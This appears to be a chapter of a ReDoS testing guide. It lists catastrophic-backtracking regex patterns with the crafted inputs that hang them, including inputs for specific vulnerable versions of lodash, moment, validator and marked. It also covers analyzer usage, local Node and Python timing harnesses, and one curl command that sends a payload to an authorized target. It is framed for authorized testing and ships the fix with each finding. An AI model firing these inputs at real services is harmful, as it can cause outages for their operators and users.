# Pattern Library, Tooling & Local Timing Harness

Copy-paste evil patterns with their killer inputs, how to drive the analyzers,
and a **local** node/python harness that proves the blow-up offline so you touch
the target only once. Everything here runs on *your* machine or an authorized
target. Legend: `‹…›` placeholder · `▸` entry · `⚑` gotcha · `★` high-signal ·
⚡ exponential · ⏱ polynomial.

---

## 1. Evil-pattern + crafted-input library

Pattern → smallest confirming input. Start exponential at n≈30 and ramp; take
polynomial to the field's max length.

```
# ── Exponential (⚡) — hang at ~n=30 ──────────────────────────────
(a+)+$                         'a'*35 + '!'
(a*)*$                         'a'*35 + '!'
(\d+)*$                        '1'*35 + '!'
([a-zA-Z]+)*$                  'a'*35 + '!'
(\w+)*$                        'a'*35 + '!'
(a|a)*$                        'a'*35 + '!'
(a|aa)+$                       'a'*35 + 'b'
(a|a?)+$                       'a'*35 + '!'
(a?)+$                         'a'*35 + '!'
(.*)*$                         'a'*35 + '\n'
^(?=(a+)+$)                    'a'*35 + '!'
(a+)+b                         'a'*35          # unanchored; required 'b' fails
nested word+whitespace  (\s+)+$               ' '*35 + '!'

# ── Polynomial (⏱) — need large n (go to field max) ──────────────
.*a.*a$                        'a'*60000
^.*.*=.*$                      '='*0 + 'a'*60000      # Cloudflare-2019 shape
\s*\S*\s*$                     ' '*60000
(\w+,)*\w+$                    'a,'*30000 + '!'
([^,]*,)*$                     'a,'*30000 + '!'

# ── Real-CVE recognition templates (confirm version first, see 02) ─
^([a-zA-Z0-9])(([\-.]|[_]+)?([a-zA-Z0-9]+))*(@){1}[a-z0-9]+[.]{1}(([a-z]{2,3})|([a-z]{2,3}[.]{1}[a-z]{2,3}))$   # ReGexLib email
^(([a-z])+.)+[A-Z]([a-z])+$    'a'*35 + '!'           # OWASP Java-classname
lodash trim/toNumber (<4.17.21)   ' '*50000 + 'a'
moment preprocessRFC2822 (<2.29.4) 'x'*12000
validator isEmail (<13.6.0)        'a'*50000 + '@'
marked inline (<0.7.0 / <4.0.10)   '`'*50000
```

⚑ The suffix must break the **anchor/required tail**, not merely one alternation
branch — that is what forces the engine through every partition.

---

## 2. Driving the analyzers

### regexploit (Doyensec) ★ — best signal, gives you the input
```bash
pipx install regexploit
# analyze source files (JS/TS/Py/C#/YAML/JSON)
regexploit-py app/**/*.py
# analyze patterns from stdin — prints worst-case example + complexity (starred?)
printf '%s\n' '([a-zA-Z]+)*$' | regexploit
#   → "Starred height ... Worst-case example: aaaa…! (exponential)"
```

### recheck — hybrid automaton + fuzz; attack string + complexity
```bash
npm i -g recheck
npx recheck check '(a|aa)+$' ''
#   → { status: 'vulnerable', complexity: {type:'exponential'}, attack: 'aa…' }
```

### Fast boolean gates (coarse; high FP — confirm hits) ⚑
```bash
node -e "console.log(require('safe-regex')('(a+)+$'))"   # false ⇒ flagged
# eslint-plugin-security → warns via detect-unsafe-regex in CI/editor
```

### Data-flow (reachability-aware, fewer FPs) ★
```bash
# CodeQL: proves a user source flows into the regex
codeql database analyze db --format=sarif-latest js/redos js/polynomial-redos
# Semgrep ReDoS rulepack
semgrep --config p/redos .
```

### Dependency scanners (find the CVE for you)
```bash
npm audit | grep -i redos
osv-scanner --lockfile=package-lock.json
pip-audit ; snyk test
```

---

## 3. LOCAL timing harness (prove it offline first) ★

Run these on **your own machine** against a pattern you suspect. They produce the
length-vs-time curve that *is* the evidence — and let you confirm the engine's
behavior before sending a single request to any target.

### Node.js (`redos-harness.js`)
```js
// node redos-harness.js '([a-zA-Z]+)*$'   — ramps n, prints time per n, stops on blow-up
const pattern = process.argv[2] || '(a+)+$';
const re = new RegExp(pattern);
const makeInput = n => 'a'.repeat(n) + '!';   // adjust char/suffix to the pattern's class
console.log(`engine: V8 (backtracking) · pattern: ${pattern}`);
for (let n = 10; n <= 60; n += 2) {
  const s = makeInput(n);
  const t0 = process.hrtime.bigint();
  re.test(s);                                  // single match, single thread
  const ms = Number(process.hrtime.bigint() - t0) / 1e6;
  console.log(`n=${n}\t${ms.toFixed(2)} ms`);
  if (ms > 5000) { console.log('>5s — super-linear confirmed, stopping'); break; }
}
```
⚑ For a safe-by-design check, compare against `node-re2`: `const RE2 =
require('re2'); new RE2(pattern).test(makeInput(60))` returns instantly — proving
the fix.

### Python (`redos_harness.py`, run isolated)
```python
# python3 -I redos_harness.py '([a-zA-Z]+)*$'
import re, sys, time
pattern = sys.argv[1] if len(sys.argv) > 1 else r'(a+)+$'
rx = re.compile(pattern)
make = lambda n: 'a' * n + '!'      # match char/suffix to the pattern
print(f'engine: python re (backtracking) · pattern: {pattern}')
for n in range(10, 61, 2):
    s = make(n); t0 = time.perf_counter()
    rx.search(s)
    ms = (time.perf_counter() - t0) * 1000
    print(f'n={n}\t{ms:.2f} ms')
    if ms > 5000:
        print('>5s — super-linear confirmed, stopping'); break
```
⚑ Compare with `google-re2` (`import re2; re2.compile(pattern).search(make(60))`)
to demonstrate the linear-engine fix.

### Interpreting the curve
```
exponential (⚡):  time roughly doubles each +1 to n  → hang at n≈30
polynomial  (⏱):  time ~squares each doubling of n   → hang only at large n
linear/none:      time flat or linear                → NOT ReDoS (or RE2 engine)
```

### One authorized remote confirmation (after the harness)
Measure a single baseline and a single crafted request, 3× each, varying only the
target field; record the delta and a short length-ramp. **Then stop** — the curve
is the finding. (Timing discipline in `04` §4–5.)
```bash
# single requests only; --form-string keeps the crafted value literal
curl -s -o /dev/null -w '%{time_total}\n' --form-string "q=$(python3 -c "print('a'*35+'!')")" https://‹authorized-target›/validate
```

---

## 4. Safe PoC hygiene

- Prove it on the **local harness** and (if in scope) **one** measured request.
- Keep the crafted input **minimal** (smallest n that crosses your delay
  threshold) — enough to show the curve, no more.
- **Never** loop concurrent/sustained requests at a target; that is volumetric
  and out of scope.
- Include the **RE2/atomic rewrite** in the same report so the fix ships with the
  finding.

Sources:
[regexploit (PyPI)](https://pypi.org/project/regexploit/) ·
[node-re2](https://github.com/uhop/node-re2) ·
[google-re2 (PyPI)](https://pypi.org/project/google-re2/) ·
[CodeQL js/redos](https://codeql.github.com/codeql-query-help/javascript/js-redos/) ·
[Snyk: ReDoS & catastrophic backtracking](https://snyk.io/blog/redos-and-catastrophic-backtracking/).
